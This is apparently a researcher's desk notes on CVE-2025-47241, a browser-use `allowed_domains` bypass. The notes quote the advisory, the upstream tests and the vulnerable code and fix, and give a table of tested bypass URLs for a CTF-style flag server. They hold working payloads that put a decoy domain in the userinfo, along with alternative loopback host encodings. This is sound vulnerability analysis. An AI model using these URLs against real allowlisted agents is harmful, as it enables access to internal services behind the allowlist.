# lane-research — CVE-2025-47241 (browser-use `allowed_domains` userinfo bypass)

Scope: desk research only. No docker, no instance start, no edits outside this file.
Primary sources read in full: GHSA advisory, PR #1561 `.diff`, `tests/test_url_allowlist_security.py` @0.1.45,
`browser_use/browser/context.py` @0.1.43 and @0.1.45 (raw), PYSEC-2026-300, CVE record.

---

## 1. Exact bypass strings named in advisory / PR / tests

### 1a. Advisory PoC (GHSA-x39x-9qw5-ghrf) — verbatim
https://github.com/browser-use/browser-use/security/advisories/GHSA-x39x-9qw5-ghrf

> "### Proof of Concept (PoC)
>
> Set allowed_domains to ['example.com'] and use the following URL:
>
> https://example.com:pass@localhost:8080
>
> This allows bypassing all whitelist controls and accessing restricted internal services."

Advisory title: **"`allowed_domains` can be bypassed by putting a decoy domain in http auth username portion of a URL"**

### 1b. Test file strings (`tests/test_url_allowlist_security.py`, added by PR #1561) — verbatim
> ```python
> assert context._is_url_allowed('https://example.com:password@malicious.com') is False
> assert context._is_url_allowed('https://example.com@malicious.com') is False
> assert context._is_url_allowed('https://example.com%20@malicious.com') is False
> assert context._is_url_allowed('https://example.com%3A@malicious.com') is False
>
> # Make sure legitimate auth credentials still work
> assert context._is_url_allowed('https://user:password@example.com') is True
> ```
> (https://github.com/browser-use/browser-use/blob/0.1.45/tests/test_url_allowlist_security.py)

So the complete set of strings named anywhere upstream:
1. `https://example.com:pass@localhost:8080`  (advisory PoC — the only exploit string)
2. `https://example.com:password@malicious.com` (test, expect False)
3. `https://example.com@malicious.com` (test, expect False)
4. `https://example.com%20@malicious.com` (test, expect False)
5. `https://example.com%3A@malicious.com` (test, expect False)
6. `https://user:password@example.com` (test, expect **True** — regression guard for legit creds)

**PASS** — the full string list above is exhaustive for advisory + PR + tests.
**FAIL (as stated)** — `http://example.com:pass@127.0.0.1:9999/flag` is **not** named in any upstream source; it is a
CTF-specific re-instantiation of the advisory PoC's shape (see §3).

---

## 2. Root cause line(s) and the fixing diff

### 2a. Vulnerable source, browser-use 0.1.43, `browser_use/browser/context.py` L752–778 — verbatim
https://raw.githubusercontent.com/browser-use/browser-use/0.1.43/browser_use/browser/context.py

```python
752:	def _is_url_allowed(self, url: str) -> bool:
753:		"""Check if a URL is allowed based on the whitelist configuration."""
754:		if not self.config.allowed_domains:
755:			return True
756:
757:		try:
758:			from urllib.parse import urlparse
759:
760:			parsed_url = urlparse(url)
761:			domain = parsed_url.netloc.lower()
762:
763:			# Special case: Allow 'about:blank' explicitly
764:			if url == 'about:blank':
765:				return True
766:
767:			# Remove port number if present
768:			if ':' in domain:
769:				domain = domain.split(':')[0]
770:
771:			# Check if domain matches any allowed domain pattern
772:			return any(
773:				domain == allowed_domain.lower() or domain.endswith('.' + allowed_domain.lower())
774:				for allowed_domain in self.config.allowed_domains
775:			)
776:		except Exception as e:
777:			logger.error(f'⛔️  Error checking URL allowlist: {str(e)}')
778:			return False
```

Root cause is exactly **L761 + L768–769**: the authorization decision is made on `netloc` (which still contains
`user:pass@`) and the "strip the port" step splits at the **first** colon, which may be a colon inside the userinfo.

### 2b. Fix — PR #1561 `.diff` (merge commit `cd2fc9178b20f1a9818bb704f301a043da194ce7`, 2025-05-03)
https://github.com/browser-use/browser-use/pull/1561.diff

```diff
-			parsed_url = urlparse(url)
-			domain = parsed_url.netloc.lower()
-
 			# Special case: Allow 'about:blank' explicitly
 			if url == 'about:blank':
 				return True
 
-			# Remove port number if present
-			if ':' in domain:
-				domain = domain.split(':')[0]
+			parsed_url = urlparse(url)
+
+			# Extract only the hostname component (without auth credentials or port)
+			# Hostname returns only the domain portion, ignoring username:password and port
+			domain = parsed_url.hostname.lower() if parsed_url.hostname else ''
```

Fixed code in 0.1.45, `context.py` L751–754 — verbatim:
```python
			parsed_url = urlparse(url)
			# Extract only the hostname component (without auth credentials or port)
			# Hostname returns only the domain portion, ignoring username:password and port
			domain = parsed_url.hostname.lower() if parsed_url.hostname else ''
```

Commits: `ebdeb61` "fix security issue with url parsing" (context.py +5/−6), `3a1fa0f` "add test"
(tests/test_url_allowlist_security.py +21), merged as `cd2fc91`, released in tag **0.1.45**
(https://github.com/browser-use/browser-use/releases/tag/0.1.45 → "🔒 fix security issue with url parsing of
`allowed_domains` by @pirate in #1561"). Fix range per PYSEC-2026-300 / OSV: `introduced: "0"`, `fixed: 0.1.45`.

**PASS** — root cause and fix are exactly as quoted; line numbers 752/769 (0.1.43) and 754 (0.1.45) verified.

---

## 3. Is `http://example.com:pass@127.0.0.1:9999/flag` the canonical PoC? Does colon-less userinfo bypass?

Empirical check against the **verbatim kit function** (`kit/browser-use-old/server.py`, allowlist `['example.com']`),
run locally with `python3` (no docker):

| # | URL | `_is_url_allowed` | `parsed.hostname` / `.port` |
|---|-----|-------------------|------------------------------|
| 1 | `http://example.com:pass@127.0.0.1:9999/flag` | **ALLOW** | `127.0.0.1` / `9999` |
| 2 | `https://example.com:pass@localhost:8080` (advisory PoC) | **ALLOW** | `localhost` / `8080` |
| 3 | `http://example.com@127.0.0.1:9999/flag` (no colon in userinfo) | **deny** | `127.0.0.1` / `9999` |
| 4 | `http://example.com@127.0.0.1/flag` | **deny** | `127.0.0.1` / `None` |
| 5 | `https://example.com@malicious.com` | **deny** | `malicious.com` / `None` |
| 6 | `https://example.com%20@malicious.com` | **deny** | `malicious.com` |
| 7 | `https://example.com%3A@malicious.com` | **deny** | `malicious.com` |
| 8 | `https://user:password@example.com` | **deny** ← *false negative in 0.1.43, fixed in 0.1.45* | `example.com` |
| 9 | `http://EXAMPLE.COM:pass@127.0.0.1:9999/flag` | **ALLOW** | `127.0.0.1` / `9999` |
| 10 | `http://example.com:@127.0.0.1:9999/flag` | **ALLOW** | `127.0.0.1` / `9999` |
| 11 | `http://sub.example.com:pass@127.0.0.1:9999/flag` | **ALLOW** | `127.0.0.1` / `9999` |
| 12 | `http://example.com.:pass@127.0.0.1:9999/flag` (trailing dot on decoy) | **deny** | `127.0.0.1` / `9999` |
| 13 | `http://example.com%3Apass@127.0.0.1:9999/flag` (encoded colon) | **deny** | `127.0.0.1` / `9999` |
| 14 | `http://127.0.0.1:9999/flag` (negative control) | **deny** | `127.0.0.1` / `9999` |
| 15 | `http://example.com:pass@[::1]:9999/flag` | **ALLOW** | `::1` / `9999` |
| 16 | `http://example.com:pass@2130706433:9999/flag` | **ALLOW** | `2130706433` / `9999` |
| 17 | `http://example.com:pass@127.0.0.1.:9999/flag` | **ALLOW** | `127.0.0.1.` / `9999` |
| 18 | `http://example.com\@127.0.0.1:9999/flag` (backslash) | **deny** | `127.0.0.1` / `9999` |
| 19 | `http://127.0.0.1:9999@example.com/flag` (reversed) | **deny** | `example.com` / `None` |

Mechanics for row 1: `netloc = 'example.com:pass@127.0.0.1:9999'` → `split(':')[0] = 'example.com'` → matches
allowlist; `parsed.hostname = '127.0.0.1'`, `parsed.port = 9999` → the fetch side
(`http.client.HTTPConnection(parsed.hostname, parsed.port or 80)`) hits the flag server.

**Claim: `http://example.com:pass@127.0.0.1:9999/flag` is the canonical PoC — PASS (qualified).**
It is the canonical *shape*, byte-for-byte equivalent in structure to the advisory's `https://example.com:pass@localhost:8080`
(decoy-username:password@target). It is not the literal upstream string; only the advisory's `localhost:8080`
version is quoted upstream.

**Claim: userinfo WITHOUT a colon (e.g. `http://example.com@127.0.0.1`) also bypasses — FAIL.**
It does **not** bypass. Without a colon the `if ':' in domain` branch is not taken (or the first colon is the port
colon after the real host), so `domain` becomes `'example.com@127.0.0.1'`, which is neither equal to `example.com`
nor ends with `.example.com` → deny. This is exactly why the upstream test asserts
`'https://example.com@malicious.com' is False` and it already held true pre-fix. **A colon in the userinfo is
mandatory** — the decoy must be the *username* of a `user:pass@` pair.

---

## 4. Second, independent vector that passes the same function?

**FAIL — no independent second vector exists in this function.** Exhaustive analysis: `urlparse` only makes
`netloc` differ from `hostname` via (a) `userinfo@` and (b) `:port`. Therefore the *only* way to make the
`netloc`-derived `domain` differ from the true `hostname` is the userinfo `@`, and to make the `split(':')[0]`
prefix clean you additionally need a `:` before the `@`. Rows 9–11, 15–17 above all pass, but every one is the
**same** vector (decoy username + colon) with cosmetic variations — none is independent:

- **Uppercase** (`EXAMPLE.COM:pass@…`, row 9): ALLOW, but only because `.lower()` is applied — same vector.
- **Empty password** (`example.com:@…`, row 10): ALLOW — same vector, minimal form.
- **Subdomain decoy** (`sub.example.com:pass@…`, row 11): ALLOW via the `endswith('.example.com')` branch — same vector.
- **Trailing dot on the decoy** (`example.com.:pass@…`, row 12): **deny** — `example.com.` fails both the equality and
  `endswith('.example.com')` tests. Not a vector.
- **Percent-encoded colon in userinfo** (`example.com%3Apass@…`, row 13): **deny** — `urlparse` does not decode `%3A`
  in `netloc`, so no literal colon appears before the `@`. Not a vector.
- **Backslash** (`example.com\@…`, row 18): **deny** — Python's `urlparse` (unlike browsers) does not treat `\` as a
  delimiter, so `domain = 'example.com\@127.0.0.1'`. Not a vector.
- **Reversed userinfo** (`127.0.0.1:9999@example.com`, row 19): deny, and useless anyway.
- **IPv6 / decimal IP / trailing-dot host** (rows 15–17): these pass the *allowlist check* only when they are the
  **target after** the userinfo trick. They are alternative *targets*, not alternative *bypasses*. Practical notes:
  `socket.getaddrinfo('2130706433') → 127.0.0.1` and `getaddrinfo('127.1') → 127.0.0.1` and
  `getaddrinfo('0x7f000001') → 127.0.0.1` all resolve, so decimal/octal/short IPv4 forms are viable **host**
  encodings; `getaddrinfo('127.0.0.1.')` **fails** (`gaierror: nodename nor servname provided`), and `[::1]`
  will not reach a server bound to `127.0.0.1` only. None of these change the root cause.

**Bonus finding (relevant, not in the advisory):** 0.1.43 also **breaks legitimate** credentialed URLs —
`https://user:password@example.com` is denied pre-fix (row 8) because `user:password` survives the first-colon
split. The 0.1.45 test's final assertion documents this regression fix.

---

## Verdict summary

| Claim | Verdict |
|---|---|
| 1. All bypass strings named upstream are the 6 listed in §1 | PASS |
| 1b. `http://example.com:pass@127.0.0.1:9999/flag` appears verbatim upstream | FAIL (not upstream; shape-equivalent) |
| 2. Root cause = `netloc.lower()` + `split(':')[0]`, context.py L761/L768-769 @0.1.43; fixed to `parsed_url.hostname` @0.1.45 L754 via PR #1561 | PASS |
| 3. `http://example.com:pass@127.0.0.1:9999/flag` is the canonical PoC | PASS (qualified: canonical *shape*; advisory literal is `https://example.com:pass@localhost:8080`) |
| 3b. Colon-less userinfo (`example.com@127.0.0.1`) also bypasses | FAIL — denied; colon in userinfo is required |
| 4. An independent second vector passes the same function | FAIL — none; all passing variants are the same userinfo+colon vector |
